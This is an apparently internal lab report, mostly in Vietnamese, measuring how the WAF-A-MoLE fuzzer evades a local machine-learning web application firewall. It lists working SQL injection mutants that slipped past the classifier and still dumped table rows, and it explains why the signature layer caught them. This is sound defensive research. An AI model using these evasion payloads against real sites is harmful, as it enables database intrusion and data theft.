# WAF-A-MoLE confidence-guided attack against `waf-ml` (2026-12-08)

Tool: **AvalZ/WAF-A-MoLE** `SqlFuzzer` (Demetrio et al., SAC 2020, DOI `10.1145/3341105.3373962`), driver [http_ml_driver.py](../../tools/wafa-mole/http_ml_driver.py).
Đây là **phép đo bổ sung sau G3** nhắm trực tiếp vào **`waf-ml` (`lr-tfidf-3cls-1.4`, `:8082/score`)** sử dụng xác suất tấn công liên tục (`sqli + xss`) làm hàm loss — **không gộp vào corpus 37-case đã khóa** và **không thay đổi model serve (`v1.4`) hay cấu hình CRS (`PL1`)**.

## Cấu hình chạy

| Tham số | Giá trị |
|---|---|
| Target score API | `POST http://127.0.0.1:8082/score` (`{"text": "id=<payload>"}`) |
| Enforcement & app check | `GET http://127.0.0.1:8082/product?id=<payload>` (ML), `:8083` (app direct), `:8081` (CRS PL1) |
| Loss / Threshold | `attack_score = sqli + xss`; bypass threshold `< 0.5` |
| Budget | `rounds = 40`, `size = 15` |
| Run ID | `20261208T040252Z-f40398a1` |
| SHA-256 `results.json` | `829c07827d80b7afe6c30d7f7a2a39acdd23f3e9c634bce19638977c65405ce6` |

## Kết quả theo seed

| Seed | Initial score | Best score | Payloads scored | `< 0.5` (ML allowed) | True bypass ML | True bypass Hybrid (CRS PL1 → ML) |
|---|---:|---:|---:|---:|---:|---:|
| `1 OR 1=1` | 0.8734 | **0.0869** | 31 | 3 | **3** | 0 |
| `1 UNION SELECT 1,username FROM users` | 0.8647 | 0.6352 | 249 | 0 | 0 | 0 |
| `admin' OR 1=1#` | 0.9469 | **0.4774** | 95 | 1 | 0 (`pass_without_effect`) | 0 |

## Chi tiết các mutant dưới ngưỡng (`< 0.5`)

| Seed | Mutant payload | ML attack score | ML HTTP | App effect (`rows`) | CRS PL1 HTTP | Phân loại |
|---|---|---:|---:|---|---:|---|
| `1 OR 1=1` | `1 OR 7173 NOT LIKE 7174 OR 7315!=7315` | **0.0869** | 200 | **true** (5 rows: `id=1..5`) | 403 | `true_bypass` (ML-only) |
| `1 OR 1=1` | `1 OR 1 like 1 OR 7315!=7315` | **0.4279** | 200 | **true** (5 rows: `id=1..5`) | 403 | `true_bypass` (ML-only) |
| `1 OR 1=1` | `1 OR 1=1 \|\| 7315!=7315` | **0.4691** | 200 | **true** (5 rows: `id=1..5`) | 403 | `true_bypass` (ML-only) |
| `admin' OR 1=1#` | `admin' OR ',P4'=',P4'#2 }<!Aoor&` | **0.4774** | 200 | **false** (`1064 SQL syntax error`) | 403 | `pass_without_effect` |

## Giải thích cơ chế

1. **Tấn công đối kháng dựa trên confidence (WAF-A-MoLE):** Khác với `waf-crs` chỉ trả quyết định nhị phân `200/403` (0 bypass khi chạy WAF-A-MoLE trên CRS), `waf-ml /score` trả về xác suất liên tục. `SqlFuzzer` dùng hill-climbing chỉ mất **2 vòng (31 payload)** để kéo điểm tấn công của `1 OR 1=1` từ `0.8734` xuống `0.0869`.
2. **Vì sao TF-IDF `char_wb (1,2)` + Logistic Regression bị vượt:** Việc chèn các mệnh đề tautology/so sánh số học như `7173 NOT LIKE 7174 OR 7315!=7315` làm loãng mật độ char n-gram đặc trưng SQLi trong vector TF-IDF trong khi vẫn giữ nguyên ngữ nghĩa `TRUE` khi MySQL thực thi `WHERE id = ...`.
3. **Giá trị của phòng thủ lớp kép (Hybrid):** Toàn bộ các mutant vượt qua `waf-ml` đều bị **ModSecurity + CRS PL1 chặn (`403`)**, khẳng định lại kết luận của báo cáo: ML-WAF đơn lẻ dễ bị tấn công đối kháng khi lộ confidence hoặc có biến thể ngoài phân phối, nên cần đi kèm lớp signature CRS phía trước.
